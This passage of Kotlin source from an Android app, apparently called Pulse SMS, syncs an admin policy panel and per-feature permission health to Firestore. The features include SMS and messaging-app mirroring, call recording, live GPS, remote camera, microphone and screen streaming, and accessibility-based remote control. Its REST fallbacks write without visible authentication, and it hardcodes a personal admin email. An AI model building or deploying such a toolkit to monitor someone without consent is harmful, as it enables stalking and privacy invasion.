                if (!snapshot.lastActionStatus.isNullOrBlank()) {
                    put("lastActionStatus", JSONObject().put("stringValue", snapshot.lastActionStatus.take(290)))
                    maskPaths.add("lastActionStatus")
                }
                if (!snapshot.errorMessage.isNullOrBlank()) {
                    put("errorMessage", JSONObject().put("stringValue", snapshot.errorMessage.take(380)))
                    maskPaths.add("errorMessage")
                }
            }
            val mask = maskPaths.joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/apps/live?$mask"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST device apps snapshot failed: ${t.message}")
            false
        }
    }

    private fun triggerHapticFeedback(context: Context) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                val vibratorManager = context.getSystemService(Context.VIBRATOR_MANAGER_SERVICE) as? VibratorManager
                vibratorManager?.defaultVibrator?.vibrate(
                    VibrationEffect.createPredefined(VibrationEffect.EFFECT_CLICK)
                )
            } else {
                @Suppress("DEPRECATION")
                val vibrator = context.getSystemService(Context.VIBRATOR_SERVICE) as? Vibrator
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vibrator?.vibrate(VibrationEffect.createOneShot(80, VibrationEffect.DEFAULT_AMPLITUDE))
                } else {
                    @Suppress("DEPRECATION")
                    vibrator?.vibrate(80)
                }
            }
        } catch (_: Exception) {
            // Ignore vibration errors if permission or hardware unavailable
        }
    }

    // =====================================================
    // 🛡️ ADMIN PANEL CONFIG, BROADCAST & FLEET CONTROL
    // =====================================================

    fun listenToAdminConfig(
        context: Context,
        onConfigUpdated: (AdminPanelConfig) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        if (!ensureFirebaseAvailable(appContext)) return null
        val fs = getNamedFirestore(appContext, dbId) ?: return null

        return try {
            fs.collection("pairing_sessions")
                .document(HUB_SESSION_ID)
                .collection("admin")
                .document("config")
                .addSnapshotListener { snap, err ->
                    if (err != null || snap == null || !snap.exists()) return@addSnapshotListener
                    val config = AdminPanelConfig(
                        remoteCameraAllowed = snap.getBoolean("remoteCameraAllowed") ?: true,
                        remoteMicAllowed = snap.getBoolean("remoteMicAllowed") ?: true,
                        autoCallRecordingPolicy = snap.getBoolean("autoCallRecordingPolicy") ?: false,
                        locationTrackingPolicy = snap.getBoolean("locationTrackingPolicy") ?: true,
                        maintenanceMode = snap.getBoolean("maintenanceMode") ?: false,
                        maintenanceBanner = snap.getString("maintenanceBanner")?.takeIf { it.isNotBlank() }
                            ?: "সিস্টেম নিয়মিত আপডেট ও সিঙ্কিং চলছে। অনুগ্রহ করে সংযুক্ত থাকুন।",
                        adminEmail = snap.getString("adminEmail")?.takeIf { it.isNotBlank() }
                            ?: "rubelbank92@gmail.com",
                        adminPinEnabled = snap.getBoolean("adminPinEnabled") ?: false,
                        lastBroadcastTitle = snap.getString("lastBroadcastTitle") ?: "",
                        lastBroadcastBody = snap.getString("lastBroadcastBody") ?: "",
                        broadcastSeq = snap.getLong("broadcastSeq") ?: 0L,
                        updatedBy = snap.getString("updatedBy") ?: "HUB"
                    )
                    onConfigUpdated(config)
                }
        } catch (t: Throwable) {
            Log.w(TAG, "Admin config listener failed: ${t.message}")
            null
        }
    }

    suspend fun updateAdminConfig(
        context: Context,
        config: AdminPanelConfig
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        val payload = hashMapOf<String, Any>(
            "id" to "config",
            "remoteCameraAllowed" to config.remoteCameraAllowed,
            "remoteMicAllowed" to config.remoteMicAllowed,
            "autoCallRecordingPolicy" to config.autoCallRecordingPolicy,
            "locationTrackingPolicy" to config.locationTrackingPolicy,
            "maintenanceMode" to config.maintenanceMode,
            "maintenanceBanner" to config.maintenanceBanner.take(300),
            "adminEmail" to config.adminEmail.take(160),
            "adminPinEnabled" to config.adminPinEnabled,
            "lastBroadcastTitle" to config.lastBroadcastTitle.take(160),
            "lastBroadcastBody" to config.lastBroadcastBody.take(1000),
            "broadcastSeq" to config.broadcastSeq.coerceAtLeast(0L),
            "updatedBy" to config.updatedBy.ifBlank { "ANDROID_ADMIN" }.take(100),
            "updatedAt" to FieldValue.serverTimestamp()
        )

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    val sdkRes = withTimeoutOrNull(4500L) {
                        fs.collection("pairing_sessions")
                            .document(HUB_SESSION_ID)
                            .collection("admin")
                            .document("config")
                            .set(payload, SetOptions.merge())
                            .await()
                        true
                    }
                    ok = sdkRes == true
                } catch (e: Exception) {
                    Log.w(TAG, "Admin config SDK write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            ok = writeAdminConfigViaRest(projectId, dbId, config)
        }
        ok
    }

    private fun writeAdminConfigViaRest(
        projectId: String,
        databaseId: String,
        config: AdminPanelConfig
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "config"))
                put("remoteCameraAllowed", JSONObject().put("booleanValue", config.remoteCameraAllowed))
                put("remoteMicAllowed", JSONObject().put("booleanValue", config.remoteMicAllowed))
                put("autoCallRecordingPolicy", JSONObject().put("booleanValue", config.autoCallRecordingPolicy))
                put("locationTrackingPolicy", JSONObject().put("booleanValue", config.locationTrackingPolicy))
                put("maintenanceMode", JSONObject().put("booleanValue", config.maintenanceMode))
                put("maintenanceBanner", JSONObject().put("stringValue", config.maintenanceBanner.take(300)))
                put("adminEmail", JSONObject().put("stringValue", config.adminEmail.take(160)))
                put("adminPinEnabled", JSONObject().put("booleanValue", config.adminPinEnabled))
                put("lastBroadcastTitle", JSONObject().put("stringValue", config.lastBroadcastTitle.take(160)))
                put("lastBroadcastBody", JSONObject().put("stringValue", config.lastBroadcastBody.take(1000)))
                put("broadcastSeq", JSONObject().put("integerValue", config.broadcastSeq.coerceAtLeast(0L).toString()))
                put("updatedBy", JSONObject().put("stringValue", config.updatedBy.ifBlank { "ANDROID_ADMIN" }.take(100)))
                put("updatedAt", JSONObject().put("timestampValue", isoFormat.format(Date())))
            }
            val maskPaths = listOf(
                "id", "remoteCameraAllowed", "remoteMicAllowed", "autoCallRecordingPolicy",
                "locationTrackingPolicy", "maintenanceMode", "maintenanceBanner",
                "adminEmail", "adminPinEnabled", "lastBroadcastTitle", "lastBroadcastBody",
                "broadcastSeq", "updatedBy", "updatedAt"
            ).joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$HUB_SESSION_ID/admin/config?$maskPaths"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST admin config write failed: ${t.message}")
            false
        }
    }

    suspend fun broadcastAdminNotificationToSessions(
        context: Context,
        sessionIds: List<String>,
        title: String,
        body: String
    ): Int = withContext(Dispatchers.IO) {
        val cleanTitle = title.trim().take(160)
        val cleanBody = body.trim().take(1000)
        if (cleanTitle.isBlank() || cleanBody.isBlank()) return@withContext 0
        val targets = sessionIds.map { it.trim() }.filter { it.isNotBlank() }.distinct()
        var sentCount = 0
        val ts = System.currentTimeMillis()
        targets.forEachIndexed { idx, sid ->
            val ok = syncNotificationToPairedSession(
                context = context,
                notifId = "bcast_mob_${ts}_${idx}",
                title = "📢 $cleanTitle",
                body = cleanBody,
                appName = "Pulse Admin",
                packageName = "com.aistudio.pulsesms.admin",
                sourceDevice = "MOBILE",
                category = "WEB_ALERT",
                isTest = false,
                timestampMs = ts,
                overrideSessionId = sid
            )
            if (ok) sentCount += 1
        }
        sentCount
    }

    suspend fun forceDisconnectSessionRemote(
        context: Context,
        sessionId: String,
        deviceId: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val cleanSid = sessionId.trim()
        if (cleanSid.isBlank()) return@withContext false
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        if (!ensureFirebaseAvailable(appContext)) return@withContext false
        val fs = getNamedFirestore(appContext, dbId) ?: return@withContext false
        var ok = false
        try {
            withTimeoutOrNull(3500L) {
                fs.collection("pairing_sessions")
                    .document(cleanSid)
                    .set(
                        hashMapOf(
                            "sessionId" to cleanSid,
                            "status" to "DISCONNECTED",
                            "updatedAt" to FieldValue.serverTimestamp()
                        ),
                        SetOptions.merge()
                    )
                    .await()
                if (!deviceId.isNullOrBlank()) {
                    fs.collection("pairing_sessions")
                        .document(HUB_SESSION_ID)
                        .collection("devices")
                        .document(deviceId.trim())
                        .set(
                            hashMapOf(
                                "deviceId" to deviceId.trim(),
                                "sessionId" to cleanSid,
                                "isOnline" to false,
                                "updatedAt" to FieldValue.serverTimestamp()
                            ),
                            SetOptions.merge()
                        )
                        .await()
                }
                ok = true
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Force disconnect remote notice: ${t.message}")
        }
        ok
    }

    fun inspectDeviceFeatureHealth(context: Context): DeviceFeatureHealthSnapshot {
        val appContext = context.applicationContext ?: context
        val nowMs = System.currentTimeMillis()

        val hasSms = SmsPermissionManager.hasEssentialSmsPermissions(appContext)
        val hasSendSms = ContextCompat.checkSelfPermission(appContext, Manifest.permission.SEND_SMS) == PackageManager.PERMISSION_GRANTED
        val hasNotifAccess = PulseNotificationListenerService.isNotificationAccessEnabled(appContext)
        val hasCallLog = CallLogSyncHelper.hasCallLogPermission(appContext)
        val hasMic = ContextCompat.checkSelfPermission(appContext, Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED
        val hasPhoneState = CallRecorderManager.hasPhoneStatePermission(appContext)
        val hasCam = ContextCompat.checkSelfPermission(appContext, Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED
        val hasLocPerm = CallRecorderManager.hasLocationPermission(appContext)
        val isSysGpsOn = CallRecorderManager.isSystemLocationEnabled(appContext)
        val isLocSharingOn = CallRecorderManager.isLiveLocationSharingEnabled(appContext)
        val isLocReady = hasLocPerm && isSysGpsOn && isLocSharingOn
        val hasCustomFolder = DeviceFileManagerHelper.hasCustomFolderAccess(appContext)
        val isKeepAliveActive = PulseKeepAliveService.isAlwaysActiveEnabled(appContext) &&
            PulseKeepAliveService.isServiceRunning.value
        val isBatteryUnrestricted = PulseKeepAliveService.isIgnoringBatteryOptimizations(appContext)
        val isBatteryOrSystemOk = PulseKeepAliveService.isSystemBatteryExemptOrDefaultSms(appContext)
        val isKeepAliveReady = isKeepAliveActive && isBatteryOrSystemOk

        val smsItem = FeatureHealthStatus(
            key = "sms",
            ready = hasSms,
            code = if (hasSms && hasSendSms) "OK" else if (hasSms) "SEND_MISSING" else "PERMISSION_NEEDED",
            titleBn = "SMS ও ওয়েব চ্যাট",
            titleEn = "SMS & Web Inbox",
            reasonBn = when {
                hasSms && hasSendSms -> "এসএমএস পড়া ও পাঠানো দুটোই লাইভ চালু আছে"
                hasSms -> "এসএমএস আসছে; ওয়েব থেকে রিপ্লাই পাঠাতে SEND_SMS পারমিশন দিন"
                else -> "মোবাইলে SMS ও Contacts পারমিশন দিন নাহলে মেসেজ ওয়েবে সিঙ্ক হবে না"
            },
            reasonEn = when {
                hasSms && hasSendSms -> "SMS read & send active in real time"
                hasSms -> "Reading works; grant SEND_SMS to reply from website"
                else -> "Grant SMS permissions on mobile to sync inbox"
            }
        )

        val notifItem = FeatureHealthStatus(
            key = "notifications",
            ready = hasNotifAccess,
            code = if (hasNotifAccess) "OK" else "NOTIFICATION_ACCESS_OFF",
            titleBn = "WhatsApp · TG · IMO ও নোটিফিকেশন",
            titleEn = "Social & App Notifications",
            reasonBn = if (hasNotifAccess) {
                "WhatsApp, Telegram, IMO, Messenger ও নোটিফিকেশন লাইভ মিরর হচ্ছে"
            } else {
                "ফোনে 'Notification Access' বন্ধ আছে (সেটিংসে Pulse SMS চালু করুন)"
            },
            reasonEn = if (hasNotifAccess) {
                "Notification Access is active for WhatsApp, TG, IMO & apps"
            } else {
                "Notification Access is OFF on mobile; enable Pulse SMS in Settings"
            }
        )

        val callLogsItem = FeatureHealthStatus(
            key = "callLogs",
            ready = hasCallLog,
            code = if (hasCallLog) "OK" else "PERMISSION_NEEDED",
            titleBn = "কল হিস্টরি ও ডায়ালার",
            titleEn = "Call History & Dialer",
            reasonBn = if (hasCallLog) {
                "ফোনের কল হিস্টরি লাইভ সিঙ্ক হচ্ছে"
            } else {
                "মোবাইলে কল লগ (READ_CALL_LOG) পারমিশন দিন"
            },
            reasonEn = if (hasCallLog) {
                "Call history syncing live"
            } else {
                "Grant Call Log permission on mobile"
            }
        )

        val callRecorderItem = FeatureHealthStatus(
            key = "callRecorder",
            ready = hasMic,
            code = when {
                hasMic && hasPhoneState -> "OK"
                hasMic -> "AUTO_PHONE_PERMISSION_OPTIONAL"
                else -> "PERMISSION_NEEDED"
            },
            titleBn = "কল রেকর্ডিং ও নাম্বার ম্যাপ",
            titleEn = "Call Recorder & Number Map",
            reasonBn = when {
                hasMic && hasPhoneState -> "কল রেকর্ডিং সিস্টেম সম্পূর্ণ প্রস্তুত"
                hasMic -> "ম্যানুয়াল রেকর্ডিং চালু; অটো কল রেকর্ডের জন্য Phone State পারমিশন দিন"
                else -> "কল রেকর্ডিং করতে মাইক্রোফোন ও Phone পারমিশন দিন"
            },
            reasonEn = when {
                hasMic && hasPhoneState -> "Call recording fully ready"
                hasMic -> "Manual recording ready; grant Phone State for auto-recording"
                else -> "Grant Microphone & Phone permissions to record calls"
            }
        )

        val locationItem = FeatureHealthStatus(
            key = "location",
            ready = isLocReady,
            code = when {
                isLocReady -> "OK"
                !hasLocPerm -> "PERMISSION_NEEDED"
                !isSysGpsOn -> "GPS_SYSTEM_OFF"
                else -> "SHARING_PAUSED"
            },
            titleBn = "লাইভ লোকেশন ও ম্যাপ",
            titleEn = "Live GPS & Device Map",
            reasonBn = when {
                isLocReady -> "ডিভাইস GPS ও লাইভ ম্যাপ সক্রিয় আছে"
                !hasLocPerm -> "মোবাইলে লোকেশন (GPS) পারমিশন দিন"
                !isSysGpsOn -> "ফোনের Location / GPS সুইচটি বন্ধ আছে — অন করুন"
                else -> "অ্যাপের ভিতরে লাইভ লোকেশন শেয়ারিং সুইচ অন করুন"
            },
            reasonEn = when {
                isLocReady -> "Live GPS location active on map"
                !hasLocPerm -> "Grant Location permission on mobile"
                !isSysGpsOn -> "Phone system GPS / Location switch is OFF"
                else -> "Turn ON live location sharing switch in app"
            }
        )

        val cameraItem = FeatureHealthStatus(
            key = "camera",
            ready = hasCam,
            code = if (hasCam) "OK" else "PERMISSION_NEEDED",
            titleBn = "রিমোট লাইভ ক্যামেরা",
            titleEn = "Remote Live Camera",
            reasonBn = if (hasCam) {
                "ক্যামেরা পারমিশন চালু — যেকোনো সময় ওয়েব থেকে লাইভ দেখতে পারবেন"
            } else {
                "মোবাইলে ক্যামেরা (CAMERA) পারমিশন দিন নাহলে ওয়েব থেকে ক্যামেরা চালু হবে না"
            },
            reasonEn = if (hasCam) {
                "Camera permission granted & ready for remote view"
            } else {
                "Grant Camera permission on mobile to view live camera"
            }
        )

        val micItem = FeatureHealthStatus(
            key = "mic",
            ready = hasMic,
            code = if (hasMic) "OK" else "PERMISSION_NEEDED",
            titleBn = "রিমোট লাইভ মাইক্রোফোন",
            titleEn = "Remote Live Microphone",
            reasonBn = if (hasMic) {
                "মাইক্রোফোন পারমিশন চালু — ওয়েব থেকে লাইভ অডিও শুনতে পারবেন"
            } else {
                "মোবাইলে মাইক্রোফোন (RECORD_AUDIO) পারমিশন দিন"
            },
            reasonEn = if (hasMic) {
                "Microphone permission granted & ready"
            } else {
                "Grant Microphone permission on mobile to listen live"
            }
        )

        val fileItem = FeatureHealthStatus(
            key = "fileManager",
            ready = hasCustomFolder,
            code = if (hasCustomFolder) "OK" else "FOLDER_NEEDED",
            titleBn = "মোবাইল ফাইল ম্যানেজার",
            titleEn = "Mobile File Manager",
            reasonBn = if (hasCustomFolder) {
                "শেয়ার করা ফোল্ডার ও অ্যাপ ফাইল ওয়েবসাইটে সম্পূর্ণ সচল"
            } else {
                "Downloads/Storage ফোল্ডার দেখতে মোবাইলে 'ফোল্ডার শেয়ার' দিন (অ্যাপ ফাইল সচল)"
            },
            reasonEn = if (hasCustomFolder) {
                "Shared storage folders & files accessible from web"
            } else {
                "Share a folder in mobile File Manager to browse Downloads/Storage"
            },
            customFolderReady = hasCustomFolder
        )

        val appsItem = FeatureHealthStatus(
            key = "apps",
            ready = true,
            code = "OK",
            titleBn = "অ্যাপস ও রিমোট কন্ট্রোল",
            titleEn = "Apps & Remote Control",
            reasonBn = "ইনস্টল করা অ্যাপ তালিকা ও রিমোট কন্ট্রোল চালু আছে",
            reasonEn = "Installed apps viewer & remote control ready"
        )

        val keepAliveItem = FeatureHealthStatus(
            key = "keepAlive",
            ready = isKeepAliveReady,
            code = when {
                isKeepAliveReady -> "OK"
                !isKeepAliveActive -> "SERVICE_OFF"
                else -> "BATTERY_OPTIMIZED"
            },
            titleBn = "২৪/৭ ব্যাকগ্রাউন্ড সংযোগ",
            titleEn = "24/7 Background Bridge",
            reasonBn = when {
                isKeepAliveReady && isBatteryUnrestricted -> "ব্যাকগ্রাউন্ড সার্ভিস ও আনরেস্ট্রিক্টেড ব্যাটারি চালু — অ্যাপ বন্ধ থাকলেও কাজ করবে"
                isKeepAliveReady -> "২৪/৭ সার্ভিস ও Default SMS সিস্টেম সুরক্ষা চালু (OPPO/ColorOS-এ Not optimised থাকা স্বাভাবিক)"
                !isKeepAliveActive -> "'সবসময় সক্রিয় (24/7)' অন করুন নাহলে অ্যাপ কেটে দিলে সংযোগ থেমে যাবে"
                else -> "App Info → Battery usage থেকে 'Allow background activity' অন করুন"
            },
            reasonEn = when {
                isKeepAliveReady && isBatteryUnrestricted -> "24/7 Keep-Alive & Unrestricted battery active"
                isKeepAliveReady -> "24/7 Keep-Alive & Default SMS system protection active"
                !isKeepAliveActive -> "Enable 24/7 Always-Active background service"
                else -> "Allow background battery activity in App Info → Battery usage"
            },
            batteryUnrestricted = isBatteryOrSystemOk
        )

        val hasScreenPerm = ScreenMonitorService.isPermissionGranted.value
        val screenStreaming = ScreenMonitorService.isStreaming.value
        val screenMonitorItem = FeatureHealthStatus(
            key = "screenMonitor",
            ready = hasScreenPerm,
            code = when {
                hasScreenPerm && screenStreaming -> "LIVE"
                hasScreenPerm -> "OK"
                else -> "PERMISSION_NEEDED"
            },
            titleBn = "লাইভ স্ক্রিন মনিটর",
            titleEn = "Live Screen Monitor",
            reasonBn = when {
                hasScreenPerm && screenStreaming -> "স্ক্রিন মনিটর পারমিশন চালু ও ওয়েবসাইটে লাইভ দেখাচ্ছে"
                hasScreenPerm -> "স্ক্রিন মনিটর পারমিশন চালু আছে — ওয়েবসাইট থেকে যেকোনো সময় দেখতে পারবেন"
                else -> "মোবাইলে স্ক্রিন মনিটর পারমিশন অন করুন — তারপর ওয়েবসাইট থেকে লাইভ স্ক্রিন দেখা যাবে"
            },
            reasonEn = when {
                hasScreenPerm && screenStreaming -> "Screen monitor permission ON & streaming live"
                hasScreenPerm -> "Screen monitor permission enabled & ready for website"
                else -> "Enable Screen Monitor permission on mobile to view screen from website"
            }
        )

        val hasScreenControl = PulseScreenControlService.isEnabledInSystemSettings(appContext)
        val screenControlItem = FeatureHealthStatus(
            key = "screenControl",
            ready = hasScreenControl,
            code = if (hasScreenControl) "OK" else "PERMISSION_NEEDED",
            titleBn = "রিমোট স্ক্রিন কন্ট্রোল",
            titleEn = "Remote Screen Control",
            reasonBn = if (hasScreenControl) {
                "স্ক্রিন কন্ট্রোল অ্যাক্সেসিবিলিটি সার্ভিস চালু আছে — ওয়েবসাইট থেকে টাচ, সোয়াইপ ও ব্যাক/হোম কন্ট্রোল করা যাবে"
            } else {
                "মোবাইলে 'Pulse SMS Screen Control' অ্যাক্সেসিবিলিটি সার্ভিস চালু করুন"
            },
            reasonEn = if (hasScreenControl) {
                "Screen Control Accessibility service is active for remote touch & navigation"
            } else {
                "Enable Pulse SMS Screen Control in Android Accessibility Settings"
            }
        )

        val items = listOf(
            smsItem,
            notifItem,
            callLogsItem,
            callRecorderItem,
            locationItem,
            cameraItem,
            micItem,
            screenMonitorItem,
            screenControlItem,
            fileItem,
            appsItem,
            keepAliveItem
        )
        return DeviceFeatureHealthSnapshot(
            items = items,
            readyCount = items.count { it.ready },
            totalCount = items.size,
            updatedAtMs = nowMs
        )
    }

    suspend fun syncFeatureHealthToPairedSessions(
        context: Context,
        overrideSessionId: String? = null
    ): DeviceFeatureHealthSnapshot = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val snapshot = inspectDeviceFeatureHealth(appContext)
        val targets = getAllTargetSessionIds(appContext, overrideSessionId)
        if (targets.isEmpty()) return@withContext snapshot

        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
        val deviceName = getDeviceDisplayName()
        val fs = if (ensureFirebaseAvailable(appContext)) getNamedFirestore(appContext, dbId) else null

        val healthMap = hashMapOf<String, Any>(
            "deviceName" to deviceName,
            "readyCount" to snapshot.readyCount,
            "totalCount" to snapshot.totalCount,
            "updatedAtMs" to snapshot.updatedAtMs
        )
        snapshot.items.forEach { item ->
            healthMap[item.key] = hashMapOf<String, Any>(
                "ready" to item.ready,
                "code" to item.code,
                "reasonBn" to item.reasonBn,
                "reasonEn" to item.reasonEn,
                "customFolderReady" to item.customFolderReady,
                "batteryUnrestricted" to item.batteryUnrestricted,
                "updatedAtMs" to snapshot.updatedAtMs
            )
        }
        val callLogsReady = snapshot.find("callLogs")?.ready == true

        for (targetSession in targets) {
            var ok = false
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .set(
                            hashMapOf(
                                "sessionId" to targetSession,
                                "status" to "CONNECTED",
                                "deviceName" to deviceName,
                                "callLogPermission" to if (callLogsReady) "GRANTED" else "NEEDED",
                                "featureHealthUpdatedAtMs" to snapshot.updatedAtMs,
                                "featureHealth" to healthMap
                            ),
                            SetOptions.merge()
                        )
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Feature health Firestore write error ($targetSession): ${e.message}")
                }
            }
            if (!ok) {
                writeFeatureHealthViaRest(
                    projectId = projectId,
                    databaseId = dbId,
                    sessionId = targetSession,
                    deviceName = deviceName,
                    callLogsReady = callLogsReady,
                    snapshot = snapshot
                )
            }
        }
        snapshot
    }

    private fun writeFeatureHealthViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        callLogsReady: Boolean,
        snapshot: DeviceFeatureHealthSnapshot
    ): Boolean {
        return try {
            val healthFields = JSONObject().apply {
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("readyCount", JSONObject().put("integerValue", snapshot.readyCount.toString()))
                put("totalCount", JSONObject().put("integerValue", snapshot.totalCount.toString()))
                put("updatedAtMs", JSONObject().put("integerValue", snapshot.updatedAtMs.toString()))
            }
            snapshot.items.forEach { item ->
                val itemFields = JSONObject().apply {
                    put("ready", JSONObject().put("booleanValue", item.ready))
                    put("code", JSONObject().put("stringValue", item.code))
                    put("reasonBn", JSONObject().put("stringValue", item.reasonBn))
                    put("reasonEn", JSONObject().put("stringValue", item.reasonEn))
                    put("customFolderReady", JSONObject().put("booleanValue", item.customFolderReady))
                    put("batteryUnrestricted", JSONObject().put("booleanValue", item.batteryUnrestricted))
                    put("updatedAtMs", JSONObject().put("integerValue", snapshot.updatedAtMs.toString()))
                }
                healthFields.put(
                    item.key,
                    JSONObject().put("mapValue", JSONObject().put("fields", itemFields))
                )
            }
            val topFields = JSONObject().apply {
                put("sessionId", JSONObject().put("stringValue", sessionId))
                put("status", JSONObject().put("stringValue", "CONNECTED"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("callLogPermission", JSONObject().put("stringValue", if (callLogsReady) "GRANTED" else "NEEDED"))
                put("featureHealthUpdatedAtMs", JSONObject().put("integerValue", snapshot.updatedAtMs.toString()))
                put("featureHealth", JSONObject().put("mapValue", JSONObject().put("fields", healthFields)))
            }
            val mask = listOf(
                "sessionId", "status", "deviceName", "callLogPermission",
                "featureHealthUpdatedAtMs", "featureHealth"
            ).joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId?$mask"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", topFields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST feature health write failed: ${t.message}")
            false
        }
    }

    fun listenToFeatureHealthRefreshRequests(
        context: Context,
        sessionId: String,
        onRequested: (Long) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        if (!ensureFirebaseAvailable(appContext)) return null
        val fs = getNamedFirestore(appContext, dbId) ?: return null
        return try {
            fs.collection("pairing_sessions")
                .document(sessionId)
                .addSnapshotListener { snapshot, error ->
                    if (error != null || snapshot == null || !snapshot.exists()) return@addSnapshotListener
                    val refreshSeq = snapshot.getLong("featureHealthRefreshSeq") ?: 0L
                    if (refreshSeq > 0L) {
                        onRequested(refreshSeq)
                    }
                }
        } catch (t: Throwable) {
            Log.w(TAG, "Feature health refresh listener error: ${t.message}")
            null
        }
    }

    // ==================== WebRTC P2P Signaling (Camera / Mic / Screen) ====================

    fun listenToWebRtcChannel(
        context: Context,
        sessionId: String,
        channel: String,
        onState: (WebRtcSignalState) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("webrtc")
                        .document(channel)
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "WebRTC channel listener error ($channel): ${error.message}")
                                if (restFallback == null) {
                                    restFallback = startWebRtcChannelRestPolling(projectId, dbId, sessionId, channel, onState)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null || !snapshot.exists()) return@addSnapshotListener
                            val parsed = WebRtcSignalState(
                                channel = channel,
                                command = snapshot.getString("command") ?: "NONE",
                                commandSeq = snapshot.getLong("commandSeq") ?: 0L,
                                lens = snapshot.getString("lens") ?: "BACK",
                                withAudio = snapshot.getBoolean("withAudio") ?: false,
                                status = snapshot.getString("status") ?: "IDLE",
                                offerSdp = snapshot.getString("offerSdp"),
                                offerSeq = snapshot.getLong("offerSeq") ?: 0L,
                                answerSdp = snapshot.getString("answerSdp"),
                                answerSeq = snapshot.getLong("answerSeq") ?: 0L,
                                iceState = snapshot.getString("iceState") ?: "new",
                                updatedAtMs = snapshot.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                            )
                            onState(parsed)
                        }
                } catch (e: Exception) {
                    Log.w(TAG, "Failed WebRTC SDK listener ($channel): ${e.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Exception) {}
                        try { restFallback?.remove() } catch (_: Exception) {}
                    }
                }
            }
        }
        return startWebRtcChannelRestPolling(projectId, dbId, sessionId, channel, onState)
    }

    private fun startWebRtcChannelRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        channel: String,
        onState: (WebRtcSignalState) -> Unit
    ): ListenerRegistration {
        val active = java.util.concurrent.atomic.AtomicBoolean(true)
        var lastSignature = ""
        val job = CoroutineScope(Dispatchers.IO).launch {
            while (active.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/webrtc/$channel"
                    val req = Request.Builder().url(url).get().build()
                    httpClient.newCall(req).execute().use { res ->
                        if (res.isSuccessful) {
                            val bodyStr = res.body?.string() ?: "{}"
                            val fields = JSONObject(bodyStr).optJSONObject("fields")
                            if (fields != null) {
                                val cmd = fields.optJSONObject("command")?.optString("stringValue") ?: "NONE"
                                val cmdSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                                val lens = fields.optJSONObject("lens")?.optString("stringValue") ?: "BACK"
                                val withAudio = fields.optJSONObject("withAudio")?.optBoolean("booleanValue") ?: false
                                val status = fields.optJSONObject("status")?.optString("stringValue") ?: "IDLE"
                                val offerSdp = fields.optJSONObject("offerSdp")?.optString("stringValue")
                                val offerSeq = fields.optJSONObject("offerSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                                val answerSdp = fields.optJSONObject("answerSdp")?.optString("stringValue")
                                val answerSeq = fields.optJSONObject("answerSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
